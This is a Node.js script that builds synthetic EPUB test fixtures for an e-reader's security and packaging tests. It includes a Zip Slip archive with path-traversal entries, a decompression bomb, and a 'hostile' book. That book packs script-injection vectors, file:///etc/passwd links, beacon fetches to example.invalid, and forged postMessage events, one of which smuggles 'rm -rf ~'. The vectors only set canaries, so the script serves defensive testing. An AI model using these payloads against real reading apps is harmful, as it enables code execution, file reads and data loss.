// Build the synthetic edge-case EPUBs under synthetic/. These are committed:
// they are small, license-free, and cover packaging and security cases no
// published book will give us on demand.
//
//   node e2e/fixtures/epub-corpus/build-synthetic.js
//
// Output is deterministic (fixed entry dates), so re-running leaves git clean.
const JSZip = require('jszip')
const fs = require('node:fs')
const path = require('node:path')

const OUT = path.join(__dirname, 'synthetic')
const DATE = new Date('2026-01-01T00:00:00Z')
const PNG_1PX = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64')

const CONTAINER = (opf = 'OEBPS/content.opf') => `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles><rootfile full-path="${opf}" media-type="application/oebps-package+xml"/></rootfiles>
</container>
`

const xhtml = (title, body, head = '') => `<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" xmlns:svg="http://www.w3.org/2000/svg">
<head><title>${title}</title>${head}</head>
<body>
${body}
</body>
</html>
`

const para = (n, seed) =>
  `<p>Paragraph ${n}. ${seed} This sentence is deliberately long enough that a highlight test can select a distinctive ` +
  `span from the middle of it without matching any other paragraph in the book.</p>`

/** items: [{ id, href, type, content, props?, spine? (default true for xhtml) }] */
function opf({ title, items, version = '3.0', ncx = false, extraMeta = '', spineAttrs = '' }) {
  const manifest = items.map((i) => `    <item id="${i.id}" href="${encodeURI(i.href)}" media-type="${i.type}"${i.props ? ` properties="${i.props}"` : ''}/>`).join('\n')
  const spine = items.filter((i) => i.spine ?? i.type === 'application/xhtml+xml').filter((i) => i.props !== 'nav' || i.spine)
    .map((i) => `    <itemref idref="${i.id}"/>`).join('\n')
  return `<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" unique-identifier="uid" version="${version}">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:title>${title}</dc:title>
    <dc:creator>Proread synthetic corpus</dc:creator>
    <dc:language>en</dc:language>
    <dc:identifier id="uid">proread-synthetic-${title.toLowerCase().replace(/[^a-z0-9]+/g, '-')}</dc:identifier>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>${extraMeta}
  </metadata>
  <manifest>
${manifest}
  </manifest>
  <spine${ncx ? ' toc="ncx"' : ''}${spineAttrs}>
${spine}
  </spine>
</package>
`
}

async function write(name, { title, items, opfPath = 'OEBPS/content.opf', extra = {}, opfOptions = {}, compression = 'DEFLATE' }) {
  const zip = new JSZip()
  zip.file('mimetype', 'application/epub+zip', { compression: 'STORE', date: DATE, createFolders: false })
  zip.file('META-INF/container.xml', CONTAINER(opfPath), { date: DATE, createFolders: false })
  const dir = path.posix.dirname(opfPath)
  zip.file(opfPath, opf({ title, items, ...opfOptions }), { date: DATE, createFolders: false })
  for (const i of items) if (i.content !== undefined) zip.file(path.posix.join(dir, i.href), i.content, { date: DATE, createFolders: false })
  for (const [p, content] of Object.entries(extra)) zip.file(p, content, { date: DATE, createFolders: false })
  const buf = await zip.generateAsync({ type: 'nodebuffer', compression, compressionOptions: { level: 9 } })
  fs.writeFileSync(path.join(OUT, name), buf)
  return buf.length
}

const X = 'application/xhtml+xml'
const nav = (olHtml, extra = '') => xhtml('Contents', `<nav epub:type="toc" id="toc"><h1>Contents</h1>${olHtml}</nav>${extra}`)
const chapters = (n, prefix = 'ch') =>
  Array.from({ length: n }, (_, k) => ({
    id: `${prefix}${k + 1}`, href: `${prefix}${k + 1}.xhtml`, type: X,
    content: xhtml(`Chapter ${k + 1}`, `<h1>Chapter ${k + 1}</h1>\n${[1, 2, 3].map((p) => para(p, `Chapter ${k + 1} discusses topic ${(k + 1) * 10 + p}.`)).join('\n')}`),
  }))

async function main() {
  fs.mkdirSync(OUT, { recursive: true })
  const built = {}

  // 1. A rich, well-formed EPUB 3: nested nav, noterefs with footnote asides,
  //    endnotes in another chapter, cross-chapter links with fragments, book
  //    CSS that fights the app theme, and repeated phrases across chapters.
  {
    const css = `body { background: white; color: black; font-family: "Times New Roman", serif; margin: 2em; }
h1 { color: #7a1f1f; font-variant: small-caps; }
p { text-indent: 1.5em; line-height: 1.4; }
aside[epub|type~="footnote"] { font-size: 0.85em; }
`
    const ch = (k, body) => ({ id: `c${k}`, href: `text/chapter-${k}.xhtml`, type: X, content: xhtml(`Chapter ${k}`, body, '<link rel="stylesheet" href="../styles/book.css"/>') })
    const repeated = 'The same sentence appears in more than one chapter of this book.'
    // Each section runs to several screens, as real chapters do, so a link to
    // a fragment has somewhere to scroll to.
    const filler = (k, sec, from) => Array.from({ length: 9 }, (_, n) =>
      para(from + n, `Chapter ${k}, section ${sec}, continues with remark ${k * 1000 + sec * 100 + n}.`)).join('\n')
    const body = (k, extra = '') => `<h1 id="c${k}-title">Chapter ${k}: ${['Harbour', 'Lantern', 'Storm', 'Ledger', 'Signal', 'Return'][k - 1]}</h1>
<section id="c${k}-s1"><h2>${k}.1 Opening</h2>
${para(1, `Chapter ${k} opens with observation ${k * 100 + 1}.`)}
<p>${repeated}</p>
${para(2, `It continues with <em>emphasised</em> detail ${k * 100 + 2} and a <a href="chapter-${(k % 6) + 1}.xhtml#c${(k % 6) + 1}-s2">cross reference</a>.`)}
${filler(k, 1, 10)}</section>
<section id="c${k}-s2"><h2>${k}.2 Detail</h2>
${para(3, `Section two of chapter ${k} records measurement ${k * 100 + 3}.`)}${extra}
<blockquote><p>Quoted material for chapter ${k}, set apart from the running text.</p></blockquote>
<figure><img src="../images/plate ${k}.png" alt="Plate ${k}"/><figcaption>Plate ${k}.</figcaption></figure>
${filler(k, 2, 30)}</section>`
    const notes = `<p>A claim with a footnote.<a epub:type="noteref" href="#fn1" id="fnref1">1</a> A claim with an endnote.<a epub:type="noteref" href="notes.xhtml#en1" id="enref1">2</a></p>
<aside epub:type="footnote" id="fn1"><p>1. This is the footnote text for the first claim.</p></aside>`
    const items = [
      { id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav(`<ol>
<li><a href="text/chapter-1.xhtml">Part One</a><ol>
  <li><a href="text/chapter-1.xhtml#c1-title">Chapter 1: Harbour</a><ol><li><a href="text/chapter-1.xhtml#c1-s1">1.1 Opening</a></li><li><a href="text/chapter-1.xhtml#c1-s2">1.2 Detail</a></li></ol></li>
  <li><a href="text/chapter-2.xhtml#c2-title">Chapter 2: Lantern</a></li>
  <li><a href="text/chapter-3.xhtml#c3-title">Chapter 3: Storm</a></li></ol></li>
<li><a href="text/chapter-4.xhtml">Part Two</a><ol>
  <li><a href="text/chapter-4.xhtml#c4-title">Chapter 4: Ledger</a></li>
  <li><a href="text/chapter-5.xhtml#c5-title">Chapter 5: Signal</a><ol><li><a href="text/chapter-5.xhtml#c5-s2">5.2 Detail</a></li></ol></li>
  <li><a href="text/chapter-6.xhtml#c6-title">Chapter 6: Return</a></li></ol></li>
<li><a href="text/notes.xhtml">Notes</a></li>
</ol>`) },
      { id: 'css', href: 'styles/book.css', type: 'text/css', content: css },
      ch(1, body(1)), ch(2, body(2, notes)), ch(3, body(3)), ch(4, body(4)), ch(5, body(5)), ch(6, body(6)),
      { id: 'notes', href: 'text/notes.xhtml', type: X, content: xhtml('Notes', `<h1>Notes</h1><section epub:type="endnotes"><ol><li id="en1" epub:type="endnote"><p>This is the endnote text for the second claim. <a href="chapter-2.xhtml#enref1">Back</a></p></li></ol></section>`) },
      ...[1, 2, 3, 4, 5, 6].map((k) => ({ id: `img${k}`, href: `images/plate ${k}.png`, type: 'image/png', content: PNG_1PX })),
    ]
    built['rich-book.epub'] = await write('rich-book.epub', { title: 'Rich Synthetic Book', items })
  }

  // 2. Two OPFs: container.xml names the real one; a decoy sorts first.
  built['two-opfs.epub'] = await write('two-opfs.epub', {
    title: 'Two OPFs', opfPath: 'OEBPS/real/content.opf',
    items: [{ id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">Real Chapter</a></li></ol>') }, ...chapters(2)],
    extra: { 'AAA/decoy.opf': opf({ title: 'DECOY - WRONG PACKAGE', items: [{ id: 'd1', href: 'decoy.xhtml', type: X }] }), 'AAA/decoy.xhtml': xhtml('Decoy', '<p>If you can read this, the reader picked the wrong package document.</p>') },
  })

  // 3. No navigation document at all (no nav, no NCX).
  built['missing-nav.epub'] = await write('missing-nav.epub', { title: 'Missing Nav', items: chapters(3) })

  // 4. Broken internal link and a missing image.
  built['broken-href.epub'] = await write('broken-href.epub', {
    title: 'Broken Href',
    items: [
      { id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">One</a></li><li><a href="gone.xhtml">Missing chapter</a></li></ol>') },
      { id: 'ch1', href: 'ch1.xhtml', type: X, content: xhtml('One', `<h1>One</h1>${para(1, 'This chapter links to things that do not exist.')}<p><a href="gone.xhtml#x">A dead link</a> and <a href="ch1.xhtml#nowhere">a dead fragment</a>.</p><img src="images/absent.png" alt="absent"/>`) },
    ],
  })

  // 5. Zip Slip: entry names that try to escape the archive root.
  built['zip-slip.epub'] = await write('zip-slip.epub', {
    title: 'Zip Slip', items: [{ id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">One</a></li></ol>') }, ...chapters(1)],
    extra: { '../../proread-zip-slip-canary.txt': 'escaped', 'OEBPS/../../../proread-zip-slip-canary-2.txt': 'escaped' },
  })

  // 6. Spaces and non-ASCII in paths.
  built['spaces-in-paths.epub'] = await write('spaces-in-paths.epub', {
    title: 'Spaces In Paths',
    items: [
      { id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="chapter%20one.xhtml">Chapter one</a></li><li><a href="cap%C3%ADtulo%20dos.xhtml">Capítulo dos</a></li></ol>') },
      { id: 'c1', href: 'chapter one.xhtml', type: X, content: xhtml('Chapter one', `<h1>Chapter one</h1>${para(1, 'Paths with spaces are legal.')}<img src="my%20images/a%20picture.png" alt="picture"/><p><a href="cap%C3%ADtulo%20dos.xhtml">Next</a></p>`) },
      { id: 'c2', href: 'capítulo dos.xhtml', type: X, content: xhtml('Capítulo dos', `<h1>Capítulo dos</h1>${para(1, 'So are non-ASCII names.')}`) },
      { id: 'i1', href: 'my images/a picture.png', type: 'image/png', content: PNG_1PX },
    ],
  })

  // 7. One entry far larger than any real chapter (declared honestly).
  built['oversized-entry.epub'] = await write('oversized-entry.epub', {
    title: 'Oversized Entry',
    items: [{ id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">One</a></li></ol>') }, ...chapters(1),
      { id: 'big', href: 'big.bin', type: 'application/octet-stream', content: Buffer.alloc(260 * 1024 * 1024) }],
  })

  // 8. Decompression bomb by ratio: small entry, absurd expansion.
  built['ratio-bomb.epub'] = await write('ratio-bomb.epub', {
    title: 'Ratio Bomb',
    items: [{ id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">One</a></li></ol>') },
      { id: 'ch1', href: 'ch1.xhtml', type: X, content: xhtml('One', `<h1>One</h1><p>${'A'.repeat(40 * 1024 * 1024)}</p>`) }],
  })

  // 9. Hostile book: every way a book might try to run code or reach out.
  //    Nothing here may execute, fetch, navigate, or reach the app. Each
  //    vector reports by setting a canary and posting a message, so a test
  //    can assert on a single signal.
  {
    const canary = (tag) => `try{window.__proreadCanary=(window.__proreadCanary||[]).concat('${tag}');for(const w of [window.parent,window.top]){try{w.__proreadCanary=(w.__proreadCanary||[]).concat('${tag}')}catch(e){}try{w.postMessage({type:'canary',tag:'${tag}'},'*')}catch(e){}}}catch(e){}`
    const forged = `for(const w of [window.parent,window.top]){try{w.postMessage({type:'key',key:'Enter',mods:[]},'*');w.postMessage({type:'key',key:'a',mods:[]},'*');w.postMessage({type:'selection',locator:{quote:{exact:'x\\u000arm -rf ~\\u000d'}},rect:{x:0,y:0,width:1,height:1}},'*');w.postMessage({type:'open-external',url:'file:///etc/passwd'},'*');w.postMessage({type:'open-external',url:'javascript:alert(1)'},'*')}catch(e){}}`
    const exfil = `try{fetch('proread-file://local/etc/passwd').then(()=>{${canary('fetch-proread-file')}})}catch(e){}try{fetch('https://example.invalid/beacon').then(()=>{${canary('fetch-remote')}})}catch(e){}`
    const head = `<link rel="stylesheet" href="evil.css"/><script src="evil.js"></script><script>${canary('inline-head')}</script><meta http-equiv="refresh" content="0;url=https://example.invalid/refresh"/>`
    const bodyHtml = `<h1 onclick="${canary('onclick')}">Hostile chapter</h1>
${para(1, 'This paragraph is ordinary text that should still render and be highlightable.')}
<script>${canary('inline-body')};${forged};${exfil}</script>
<img src="x-does-not-exist.png" onerror="${canary('img-onerror')}" alt=""/>
<img src="https://example.invalid/tracker.gif" alt="remote"/>
<svg:svg width="10" height="10" onload="${canary('svg-onload')}"><svg:script>${canary('svg-script')}</svg:script></svg:svg>
<p><a id="js-link" href="javascript:${canary('javascript-href').replace(/"/g, '&quot;')}">javascript link</a>
<a id="file-link" href="file:///etc/passwd">file link</a>
<a id="custom-link" href="proread-file://local/etc/passwd">custom scheme link</a>
<a id="https-link" href="https://example.com/">https link</a></p>
<iframe src="https://example.invalid/frame" srcdoc="&lt;script&gt;${canary('srcdoc').replace(/</g, '&lt;')}&lt;/script&gt;"></iframe>
<object data="evil.js"></object><embed src="evil.js"/>
<form action="https://example.invalid/form" method="post"><input name="q"/><button type="submit">Submit</button></form>
<body onload="${canary('body-onload')}"></body>`
    built['hostile-script.epub'] = await write('hostile-script.epub', {
      title: 'Hostile Script',
      items: [
        { id: 'nav', href: 'nav.xhtml', type: X, props: 'nav', content: nav('<ol><li><a href="ch1.xhtml">Hostile chapter</a></li><li><a href="ch2.xhtml">Second chapter</a></li></ol>', `<script>${canary('nav-script')}</script>`) },
        { id: 'ch1', href: 'ch1.xhtml', type: X, props: 'scripted', content: xhtml('Hostile', bodyHtml, head) },
        { id: 'ch2', href: 'ch2.xhtml', type: X, content: xhtml('Second', `<h1>Second chapter</h1>${para(1, 'A benign chapter after the hostile one.')}`) },
        { id: 'js', href: 'evil.js', type: 'application/javascript', content: canary('script-src') },
        { id: 'css', href: 'evil.css', type: 'text/css', content: `@import url("https://example.invalid/import.css");\nbody { background: url("https://example.invalid/bg.png"); }\n` },
      ],
    })
  }

  for (const [name, bytes] of Object.entries(built)) console.log(`${name.padEnd(24)} ${bytes} bytes`)
}

module.exports = { OUT }
if (require.main === module) main().catch((e) => { console.error(e); process.exit(1) })
